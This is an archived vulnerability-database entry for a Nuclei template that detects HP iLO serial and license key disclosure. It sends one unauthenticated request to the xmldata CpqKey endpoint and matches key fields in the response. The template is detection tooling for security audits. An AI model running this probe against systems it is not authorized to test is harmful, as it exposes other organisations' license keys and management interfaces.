---
title: 'hp-ilo-serial-key-disclosure: HP iLO Serial Key - Detect'
cve: ''
severity: 中危
type: ''
vendor: ''
product: HP iLO
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/hp-ilo-serial-key-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/5SXz8GDxHpnJjrKgyjUli5fdaougZ-FZcnE6-G8K9gjJqrPkQguhyzWOHgJx3vyr72B_6hkcNO6om8Qm89HlCf5er76uuCC0ZRXO8Wc
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/exposures/configs/hp-ilo-serial-key-disclosure.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.2
- https://www.rapid7.com/db/vulnerabilities/hp-ilo-cve-2020-7202/
- https://nvd.nist.gov/vuln/detail/CVE-2020-7202
- https://github.com/airbus-seclab/ilo4_toolbox/issues/6
- https://community.spiceworks.com/t/hp-ilo-5-firmware-2-44-still-shows-serial-number-cve-2020-7202/820916
---

# hp-ilo-serial-key-disclosure: HP iLO Serial Key - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5SXz8GDxHpnJjrKgyjUli5fdaougZ-FZcnE6-G8K9gjJqrPkQguhyzWOHgJx3vyr72B_6hkcNO6om8Qm89HlCf5er76uuCC0ZRXO8Wc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：HP iLO
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HP iLO serial key was detected.

## PoC

```yaml
id: hp-ilo-serial-key-disclosure

info:
  name: HP iLO Serial Key - Detect
  author: dhiyaneshDk
  severity: medium
  description: HP iLO serial key was detected.
  reference:
    - https://github.com/detectify/ugly-duckling/blob/master/modules/crowdsourced/hp-ilo-serial-key-disclosure.json
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-200
  metadata:
    max-request: 1
  tags: exposure,config,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/xmldata?item=CpqKey"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "LTYPE"
          - "LNAME"
          - "KEY"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100a1305dfe168fa8624856c3ba1ec79424777090a6a244343e63819f5b8f1691cf022100e918c71bf664d054aec5d8c7e17da5dac06246497ce8a9c93f8d80e53283533b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hp-ilo-serial-key-disclosure-hp-ilo-serial-key-detect.yaml`](../../pocs/2025/2025_hp-ilo-serial-key-disclosure-hp-ilo-serial-key-detect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/hp-ilo-serial-key-disclosure.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/exposures/configs/hp-ilo-serial-key-disclosure.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.2
- https://www.rapid7.com/db/vulnerabilities/hp-ilo-cve-2020-7202/
- https://nvd.nist.gov/vuln/detail/CVE-2020-7202
- https://github.com/airbus-seclab/ilo4_toolbox/issues/6
- https://community.spiceworks.com/t/hp-ilo-5-firmware-2-44-still-shows-serial-number-cve-2020-7202/820916
